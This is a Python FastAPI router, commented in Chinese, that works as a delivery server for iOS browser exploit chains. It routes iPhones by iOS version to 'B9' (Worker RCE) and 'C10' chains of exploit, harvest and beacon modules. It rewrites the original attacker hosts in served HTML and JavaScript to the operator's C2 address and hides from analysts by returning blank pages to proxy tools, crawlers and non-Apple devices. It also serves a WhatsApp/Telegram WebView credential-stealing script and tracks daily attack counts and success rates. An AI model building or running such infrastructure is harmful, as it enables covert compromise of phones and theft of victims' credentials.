"""
V2 iOS 18+ 攻击链路由
整合自系统2-pgone-ck7的B9/C10链路

版本路由：
  - iOS 13-17: 不处理（走原版 static_files.py 的 Coruna 链）
  - iOS 18:    B9 链（b.html → f.html → r.js → Worker RCE）
  - iOS 19+/26: C10 链（b.html → root.js → 三线并发 exploit）
  - 非iPhone:  屏蔽

B9 文件结构:
  b.html, f.html, r.js, m.js, m6.js, w4.js, w6.js

C10 文件结构:
  b.html, root.js, pe_main.js, 404.html
  profiles/ios_26_0.json, ios_26_1.json
  chains/liangri/*.js, chains/liangri_26/*.js
  client/*.js (28个exploit/harvest/beacon模块)

安全措施:
  - UA 检测: 仅 iPhone/iPad Safari
  - 反抓包: 检测 Charles/Fiddler/mitmproxy 代理 UA
  - 中文日志
"""
import os
import re
import gzip
import mimetypes
import logging
from pathlib import Path

from fastapi import APIRouter, Request, HTTPException
from fastapi.responses import FileResponse, HTMLResponse, Response

from app.config import settings
from app.logger import logger
from app.utils.chain_logger import (
    CHAIN_B9, CHAIN_C10, B9_FILE_STEP_MAP, C10_FILE_STEP_MAP,
    B9_VISIT, C10_VISIT, log_chain_step, parse_ios_from_ua,
)

router = APIRouter(tags=["攻击链"])

# 攻击链文件根目录
_CHAINS_DIR = os.path.join(
    os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
    "chains"
)

_BLANK_HTML = (
    '<!DOCTYPE html><html><head><meta charset="utf-8">'
    '<title>404</title></head><body></body></html>'
)

# 静态文件访问日志
_chain_access_logger = logging.getLogger("ios_admin.chain")
_chain_log_dir = os.path.join(
    os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
    "logs"
)
os.makedirs(_chain_log_dir, exist_ok=True)
_chain_log_file = os.path.join(_chain_log_dir, "chain_access.log")
_chain_fh = logging.FileHandler(_chain_log_file, encoding="utf-8")
_chain_fh.setLevel(logging.INFO)
_chain_fh.setFormatter(logging.Formatter("%(asctime)s | %(message)s", "%Y-%m-%d %H:%M:%S"))
if not _chain_access_logger.handlers:
    _chain_access_logger.addHandler(_chain_fh)
    _chain_access_logger.propagate = False


def _get_client_ip(request: Request) -> str:
    forwarded = request.headers.get("X-Forwarded-For")
    if forwarded:
        return forwarded.split(",")[0].strip()
    real_ip = request.headers.get("X-Real-IP")
    if real_ip:
        return real_ip.strip()
    return request.client.host if request.client else "unknown"


def _parse_ios_version(ua: str) -> tuple:
    """从 User-Agent 提取 iOS 版本号。返回 (major, minor, patch) 或 None"""
    m = re.search(r'(?:iPhone|iPad|iPod).*?OS (\d+)[_.](\d+)(?:[_.](\d+))?\s', ua)
    if m:
        return int(m.group(1)), int(m.group(2)), int(m.group(3) or 0)

    m = re.search(r'CPU OS (\d+)[_.](\d+)', ua)
    if m:
        return int(m.group(1)), int(m.group(2)), 0

    # Safari Version/26 可能表示 iOS 26 beta
    m = re.search(r'Version/(\d+)(?:\.(\d+))?.*Safari', ua)
    if m:
        ver = int(m.group(1))
        if ver >= 26:
            return ver, int(m.group(2) or 0), 0

    return None


def _is_safe_request(request: Request) -> tuple:
    """
    安全检测。返回 (is_safe, reason, ios_version)。
    """
    ua = request.headers.get("user-agent", "")

    if not ua:
        return False, "无UA头", None

    # 必须是 Apple 设备
    is_apple = any(k in ua for k in ("iPhone", "iPad", "iPod"))
    # iPad 桌面模式检测
    is_ipad_desktop = "Macintosh" in ua and "Safari" in ua

    if not is_apple and not is_ipad_desktop:
        return False, "非Apple设备", None

    # 屏蔽 PC/Android
    if any(k in ua for k in ("Android", "Windows NT", "Linux x86_64")):
        return False, "PC/Android设备", None

    # 屏蔽抓包工具
    proxy_signatures = (
        "Charles", "Fiddler", "mitmproxy", "Proxyman",
        "HTTPToolKit", "Surge",
    )
    if any(sig.lower() in ua.lower() for sig in proxy_signatures):
        return False, "代理工具", None

    # 屏蔽爬虫
    bot_signatures = (
        "bot", "spider", "crawler", "python-requests",
        "curl", "wget", "scrapy", "httpclient", "java/",
    )
    if any(sig.lower() in ua.lower() for sig in bot_signatures):
        return False, "爬虫", None

    ios_ver = _parse_ios_version(ua)

    return True, "", ios_ver


def _get_chain_for_version(ios_version: tuple) -> str:
    """根据 iOS 版本返回攻击链名称"""
    if ios_version is None:
        return "coruna"

    major = ios_version[0]
    if major <= 17:
        return "coruna"
    elif major == 18:
        return "B9"
    else:
        return "C10"


def _inject_c2_url(content: bytes, request: Request) -> bytes:
    """
    在 B9/C10 文件中注入 C2 地址，替换原有的 mkl3.xyz / k68k.xyz。
    只对 HTML 和 JS 文件生效。
    """
    from app.routers.static_files import _get_c2_public_origin

    text = content.decode("utf-8", errors="replace")
    c2_url = _get_c2_public_origin(request)

    # 替换系统2的 API 和 C2 地址
    text = text.replace("https://mkl3.xyz", c2_url)
    text = text.replace("https://k68k.xyz", c2_url)
    text = text.replace("http://mkl3.xyz", c2_url)
    text = text.replace("http://k68k.xyz", c2_url)

    return text.encode("utf-8")


def _safe_path(base_dir: str, filename: str) -> str:
    """防路径穿越"""
    base = Path(base_dir).resolve()
    file_path = (base / filename).resolve()
    if not str(file_path).startswith(str(base)):
        raise HTTPException(status_code=403, detail="Path traversal denied")
    return str(file_path)


def _serve_chain_file(file_path: str, request: Request, chain_name: str) -> Response:
    """服务攻击链文件，支持 C2 地址注入"""
    client_ip = _get_client_ip(request)

    if not os.path.isfile(file_path):
        logger.warning(f"[攻击链] 404: {file_path} from {client_ip}")
        _chain_access_logger.info(f"404 | {chain_name} | {request.url.path} | {client_ip}")
        return HTMLResponse(content=_BLANK_HTML, status_code=404)

    content_type, _ = mimetypes.guess_type(file_path)
    if content_type is None:
        content_type = "application/octet-stream"

    basename = os.path.basename(file_path)
    needs_injection = basename.endswith((".html", ".htm", ".js"))

    with open(file_path, "rb") as f:
        raw = f.read()

    if needs_injection:
        raw = _inject_c2_url(raw, request)

    _chain_access_logger.info(f"200 | {chain_name} | {request.url.path} | {client_ip} | {len(raw)}B")
    logger.info(f"[攻击链] ↓ {chain_name}/{basename} [{content_type}] [{client_ip}]")

    headers = {
        "Cache-Control": "no-store",
        "X-Content-Type-Options": "nosniff",
    }

    # JS 文件 gzip 压缩
    if basename.endswith(".js") and len(raw) > 1024:
        compressed = gzip.compress(raw)
        return Response(
            content=compressed,
            media_type=content_type,
            headers={**headers, "Content-Encoding": "gzip"},
        )

    return Response(content=raw, media_type=content_type, headers=headers)


# ══════════════════════════════════════════════════════════════
# B9 路由（iOS 18）
# ══════════════════════════════════════════════════════════════

def _serve_b9_inner(file_path: str, request: Request):
    """B9 攻击链文件服务"""
    is_safe, reason, ios_ver = _is_safe_request(request)
    client_ip = _get_client_ip(request)
    ua = request.headers.get("user-agent", "")
    basename = os.path.basename(file_path)
    step = B9_FILE_STEP_MAP.get(basename, B9_VISIT)

    if not is_safe:
        logger.warning(f"[攻击链] B9 屏蔽: {reason} from {client_ip}")
        _chain_access_logger.info(f"BLOCK | B9 | {reason} | {client_ip}")
        log_chain_step(
            chain=CHAIN_B9, step=step, level="WARN",
            message=f"B9 屏蔽: {reason}，文件={basename}",
            ip=client_ip, ua=ua,
        )
        return HTMLResponse(content=_BLANK_HTML, status_code=404)

    log_chain_step(
        chain=CHAIN_B9, step=step, level="INFO",
        message=f"B9 加载文件: {basename}",
        ip=client_ip, ua=ua, extra={"file": basename},
    )
    b9_dir = os.path.join(_CHAINS_DIR, "B9")
    fp = _safe_path(b9_dir, file_path)
    return _serve_chain_file(fp, request, "B9")


@router.get("/B9/{file_path:path}")
def serve_b9(file_path: str, request: Request):
    return _serve_b9_inner(file_path, request)


@router.get("/b9/{file_path:path}")
def serve_b9_lower(file_path: str, request: Request):
    return _serve_b9_inner(file_path, request)


# ══════════════════════════════════════════════════════════════
# C10 路由（iOS 19+/26）
# ══════════════════════════════════════════════════════════════

def _serve_c10_inner(file_path: str, request: Request):
    """C10 攻击链文件服务"""
    is_safe, reason, ios_ver = _is_safe_request(request)
    client_ip = _get_client_ip(request)
    ua = request.headers.get("user-agent", "")
    basename = os.path.basename(file_path)
    step = C10_FILE_STEP_MAP.get(basename, C10_VISIT)

    if not is_safe:
        logger.warning(f"[攻击链] C10 屏蔽: {reason} from {client_ip}")
        _chain_access_logger.info(f"BLOCK | C10 | {reason} | {client_ip}")
        log_chain_step(
            chain=CHAIN_C10, step=step, level="WARN",
            message=f"C10 屏蔽: {reason}，文件={basename}",
            ip=client_ip, ua=ua,
        )
        return HTMLResponse(content=_BLANK_HTML, status_code=404)

    log_chain_step(
        chain=CHAIN_C10, step=step, level="INFO",
        message=f"C10 加载文件: {basename}",
        ip=client_ip, ua=ua, extra={"file": basename},
    )
    c10_dir = os.path.join(_CHAINS_DIR, "C10")
    fp = _safe_path(c10_dir, file_path)
    return _serve_chain_file(fp, request, "C10")


@router.get("/C10/{file_path:path}")
def serve_c10(file_path: str, request: Request):
    return _serve_c10_inner(file_path, request)


@router.get("/c10/{file_path:path}")
def serve_c10_lower(file_path: str, request: Request):
    return _serve_c10_inner(file_path, request)


@router.get("/js/ghb_wa_tg_webview_creds.js")
def serve_webview_creds_js():
    """13–17 落地页可引用的 WA/TG WebView 凭证脚本（与 C10 client 同源）."""
    fp = os.path.join(_CHAINS_DIR, "C10", "client", "ghb_wa_tg_webview_creds.js")
    if not os.path.isfile(fp):
        raise HTTPException(status_code=404)
    with open(fp, "rb") as f:
        raw = f.read()
    return Response(
        content=raw,
        media_type="application/javascript",
        headers={"Cache-Control": "no-store"},
    )


# ══════════════════════════════════════════════════════════════
# 管理接口
# ══════════════════════════════════════════════════════════════

def _chain_stats_payload(chain_key: str) -> dict:
    """B9/C10 链状态摘要，供管理后台统计卡使用。"""
    from app.utils.chain_access_log import count_today_chain_hits, read_chain_access_logs

    chain_dir = os.path.join(_CHAINS_DIR, chain_key)
    file_count = 0
    if os.path.isdir(chain_dir):
        for _root, _dirs, filenames in os.walk(chain_dir):
            file_count += len(filenames)
    status = "active" if file_count > 0 else "未部署"
    today = count_today_chain_hits(chain_key.upper())
    total, _ = read_chain_access_logs(chain=chain_key.upper(), page=1, page_size=500)
    success_rate = 0
    if total > 0:
        _, sample = read_chain_access_logs(chain=chain_key.upper(), page=1, page_size=min(total, 200))
        ok = sum(1 for r in sample if str(r.get("status_code")) == "200")
        success_rate = round(ok / len(sample) * 100, 1) if sample else 0
    return {
        "status": status,
        "today_attacks": today,
        "success_rate": success_rate,
        "files": file_count,
        "chain": chain_key,
    }


@router.get("/api/v2/chains/b9/stats")
def b9_chain_stats():
    from app.utils.response import success
    return success(data=_chain_stats_payload("B9"))


@router.get("/api/v2/chains/c10/stats")
def c10_chain_stats():
    from app.utils.response import success
    return success(data=_chain_stats_payload("C10"))


@router.get("/chain/status")
def chain_status():
    """攻击链状态概览（master 调试用）"""
    b9_dir = os.path.join(_CHAINS_DIR, "B9")
    c10_dir = os.path.join(_CHAINS_DIR, "C10")

    def _count_files(d):
        if not os.path.isdir(d):
            return 0, []
        files = []
        for root, dirs, filenames in os.walk(d):
            for f in filenames:
                rel = os.path.relpath(os.path.join(root, f), d)
                size = os.path.getsize(os.path.join(root, f))
                files.append({"path": rel, "size": size})
        return len(files), files

    b9_count, b9_files = _count_files(b9_dir)
    c10_count, c10_files = _count_files(c10_dir)

    return {
        "chains": {
            "coruna": {
                "status": "active",
                "description": "iOS 13-17 Coruna 链（原版 static_files.py）",
                "note": "由原版路由处理，不走此模块",
            },
            "B9": {
                "status": "active" if b9_count > 0 else "未部署",
                "description": "iOS 18 B9 链",
                "version_range": "18.0 - 18.7",
                "files": b9_count,
                "file_list": b9_files[:20],
                "expected_files": ["b.html", "f.html", "r.js", "m.js", "m6.js", "w4.js", "w6.js"],
            },
            "C10": {
                "status": "active" if c10_count > 0 else "未部署",
                "description": "iOS 19+/26 C10 链",
                "version_range": "19.0+, 26.0+",
                "files": c10_count,
                "file_list": c10_files[:30],
                "expected_dirs": ["profiles/", "chains/liangri/", "chains/liangri_26/", "client/"],
            },
        },
        "chains_dir": _CHAINS_DIR,
        "version_routing": {
            "iOS 13-17": "Coruna (原版 static_files.py)",
            "iOS 18": "B9/b.html → r.js → Worker(w4/w6) → RCE(m.js)",
            "iOS 19+/26": "C10/b.html → root.js → 三线并发(liangri_26 + nextgen + godkiller)",
        },
    }


@router.get("/chain/logs")
def chain_logs():
    """攻击链访问日志（最近100条）"""
    log_path = _chain_log_file
    if not os.path.isfile(log_path):
        return {"logs": [], "total": 0}

    try:
        with open(log_path, "r", encoding="utf-8") as f:
            lines = f.readlines()
        recent = lines[-100:] if len(lines) > 100 else lines
        return {
            "logs": [line.strip() for line in reversed(recent) if line.strip()],
            "total": len(lines),
        }
    except Exception as e:
        return {"logs": [], "error": str(e)}
